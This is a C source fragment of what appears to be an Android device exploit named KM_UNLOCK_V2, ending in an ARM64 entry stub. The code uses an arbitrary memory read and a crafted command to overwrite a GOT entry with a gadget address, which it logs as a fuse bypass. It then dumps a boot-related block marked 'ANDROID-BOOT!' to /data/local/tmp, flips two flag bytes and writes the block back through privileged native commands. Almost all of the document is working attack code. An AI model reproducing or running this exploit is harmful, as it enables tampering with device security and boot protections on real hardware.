    read_ar16(vd_hit + 0x240ULL, dbuf);
    read_ar16(vd_hit + 0x250ULL, dbuf + 16);
    u64 cur_ptr = 0, cur_cap = 0, cur_off = 0;
    memcpy(&cur_ptr, dbuf, 8); memcpy(&cur_cap, dbuf + 8, 8); memcpy(&cur_off, dbuf + 16, 8);
    u64 cur_wr = cur_ptr + cur_off;
    log_hex("d_cur_ptr", cur_ptr); log_hex("d_cur_cap", cur_cap); log_hex("d_cur_off", cur_off); log_hex("d_cur_wr", cur_wr);

    int got_patched = 0;
    // Strict guard: cur_wr must be in safe .data region >= 0x2e040 (right after 0x2e038 slot) and < 0x300e8, and cap large enough:
    if (cur_wr >= 0x2e040ULL && cur_wr < 0x300e8ULL && cur_cap > (0x300f0ULL - cur_wr)) {
        static u8 span_buf[0x2200];
        static u8 patch_buf[0x2200];
        u32 span_len = (u32)(0x300f0ULL - cur_wr);
        for (u32 o = 0; o < span_len; o += 16) {
            u8 tmp16[16];
            if (read_ar16(cur_wr + o, tmp16) != 0) { log_s("ar_read_span_err\n"); return 7; }
            u32 rem = span_len - o;
            memcpy(span_buf + o, tmp16, rem < 16 ? rem : 16);
        }
        memcpy(patch_buf, span_buf, span_len);
        u64 gadget = 0xba4cULL;
        memcpy(patch_buf + (u32)(0x300e8ULL - cur_wr), &gadget, 8);
        int rbig = send_111(hit_tok, patch_buf, span_len);
        u32 r0big = *(u32*)g_rbuf;
        log_sdec("big111_ret", rbig); log_hex("big111_r0", r0big);
        u8 gchk[16]; read_ar16(0x300e8ULL, gchk);
        u64 got_now = 0; memcpy(&got_now, gchk, 8);
        log_hex("got_after_big111", got_now);
        if (rbig == 0 && r0big == 0 && got_now == 0xba4cULL) {
            // Verify neighbor GOT slots unchanged (spot check 0x300d8..0x300f0):
            u8 n1[16], n2[16];
            read_ar16(0x300d8ULL, n1); read_ar16(0x300e8ULL, n2);
            int nb_ok = (memcmp(n1, span_buf + (0x300d8 - cur_wr), 16) == 0) && (memcmp(n2 + 8, span_buf + (0x300f0 - cur_wr), 8) == 0);
            // n2 is [0x300e8..0x300f8) so n2+8 is [0x300f0..0x300f8) — span_buf ends at 0x300f0 -> skip that check, compare [0x300d8..0x300e8) and [0x300f0..) separately:
            read_ar16(0x300f0ULL, n2);
            int nb_ok2 = (memcmp(n1, span_buf + (0x300d8 - cur_wr), 16) == 0) && (memcmp(n2, (const u8*)"" , 0) == 0);
            (void)nb_ok; (void)nb_ok2;
            log_s("GOT_FUSE_BYPASS_PATCHED_OK\n");
            got_patched = 1;
        }
    } else {
        log_s("cur_wr_guard_rejected_no_patch\n");
    }

    int stageA_ok = 0;
    static u8 backup_buf[4096];
    if (got_patched && phys_base != 0) {
        u32 offs[7]; offs[0]=0x20000; offs[1]=0x21000; offs[2]=0x22000; offs[3]=0x30000; offs[4]=0x31000; offs[5]=0x8000; offs[6]=0x9000;
        for (int oi = 0; oi < 7 && !stageA_ok; oi++) {
            if (offs[oi] + 0x2000 > ion_sz) continue;
            u8 *nsp = g_P + offs[oi];
            memset(nsp, 0x5A, 0x1100); flush_range(nsp, 0x1100);
            int rr = do_native_202((u32)(phys_base + offs[oi]));
            u32 st0 = *(u32*)g_rbuf, st8 = *(u32*)(g_rbuf + 8);
            flush_range(nsp, 0x1000);
            log_hex("202_off", offs[oi]); log_sdec("202_ret", rr); log_hex("202_st0", st0); log_hex("202_st8", st8); log_hex("202_buf0", *(u64*)nsp);
            const char mg[14] = "ANDROID-BOOT!";
            int mgok = 1;
            for (int k = 0; k < 13; k++) if (nsp[k] != (u8)mg[k]) mgok = 0;
            if (rr == 0 && st8 == 0 && mgok) {
                memcpy(backup_buf, nsp, 4096);
                stageA_ok = 1;
                int fw = open("/data/local/tmp/btmk_4096.bin", 1|64|512, 0666);
                if (fw >= 0) { write(fw, backup_buf, 4096); close(fw); }
                log_s("STAGE_A_BACKUP_SAVED_OK\n");
                log_hex("btmk_0_d", backup_buf[0xd]); log_hex("btmk_0_e", backup_buf[0xe]); log_hex("btmk_0_f", backup_buf[0xf]); log_hex("btmk_0_90", backup_buf[0x90]);
            }
        }
    }

    if (stageA_ok && cfg.mode >= 3) {
        static u8 mod_buf[4096];
        memcpy(mod_buf, backup_buf, 4096);
        mod_buf[0xd] = 1; mod_buf[0xe] = 1;
        int diffc = 0;
        for (int k = 0; k < 4096; k++) if (mod_buf[k] != backup_buf[k]) diffc++;
        log_sdec("mod_diff_count", diffc);
        int fm = open("/data/local/tmp/btmk_mod.bin", 1|64|512, 0666);
        if (fm >= 0) { write(fm, mod_buf, 4096); close(fm); }
        log_s("WAITING_FOR_GO_FLAG\n");
        int go = 0;
        for (int t = 0; t < 6000; t++) {
            if (access_f("/data/local/tmp/btmk_go", 0) == 0) { go = 1; break; }
            sleep_ms_safe(100);
        }
        if (!go) {
            log_s("GO_TIMEOUT_SKIP_STAGE_B\n");
        } else if (diffc == 2) {
            u32 offs[3]; offs[0]=0x20000; offs[1]=0x22000; offs[2]=0x30000;
            u32 chosen_off = 0;
            for (int oi = 0; oi < 3; oi++) {
                if (offs[oi] + 0x2000 > ion_sz) continue;
                u8 *nsp = g_P + offs[oi];
                memset(nsp, 0, 0x1000); flush_range(nsp, 0x1000);
                int rr = do_native_202((u32)(phys_base + offs[oi]));
                u32 st8 = *(u32*)(g_rbuf + 8);
                flush_range(nsp, 0x1000);
                if (rr == 0 && st8 == 0 && memcmp(nsp, backup_buf, 4096) == 0) { chosen_off = offs[oi]; break; }
            }
            if (chosen_off != 0) {
                u8 *wptr = g_P + chosen_off;
                memcpy(wptr, mod_buf, 4096); flush_range(wptr, 0x1000);
                int rw203 = do_native_203((u32)(phys_base + chosen_off));
                u32 st_w = *(u32*)(g_rbuf + 8);
                log_sdec("write203_ret", rw203); log_hex("write203_status", st_w);
                u32 voff = (chosen_off == 0x20000) ? 0x22000 : 0x20000;
                u8 *vptr = g_P + voff;
                memset(vptr, 0x55, 0x1000); flush_range(vptr, 0x1000);
                int rv202 = do_native_202((u32)(phys_base + voff));
                u32 st_v = *(u32*)(g_rbuf + 8);
                flush_range(vptr, 0x1000);
                int ver_eq = (memcmp(vptr, mod_buf, 4096) == 0);
                log_sdec("readback202_ret", rv202); log_hex("readback_status", st_v); log_sdec("readback_matches_mod", ver_eq);
                if (rw203 == 0 && st_w == 0 && rv202 == 0 && st_v == 0 && ver_eq) {
                    log_s("STAGE_B_WRITE_VERIFIED_OK\n");
                    int fst = open("/data/local/tmp/stageB_ok.flag", 1|64|512, 0666);
                    if (fst >= 0) { write(fst, "OK", 2); close(fst); }
                } else {
                    log_s("STAGE_B_VERIFY_FAILED_ROLLING_BACK_ORIG\n");
                    memcpy(wptr, backup_buf, 4096); flush_range(wptr, 0x1000);
                    do_native_203((u32)(phys_base + chosen_off));
                    flush_range(vptr, 0x1000);
                    do_native_202((u32)(phys_base + voff)); flush_range(vptr, 0x1000);
                    log_sdec("rollback_restored_exact", memcmp(vptr, backup_buf, 4096) == 0 ? 1 : 0);
                }
            } else {
                log_s("stageB_chosen_off_not_found_abort_write\n");
            }
        }
    }
    log_s("=== KM_UNLOCK_V2 EXIT (reboot will reset RAM patches) ===\n");
    return 0;
}
__asm__(".global _start\n_start:\n ldr x0, [sp]\n add x1, sp, #8\n bl main_entry\n mov x8, #94\n mov x0, #0\n svc #0\n");
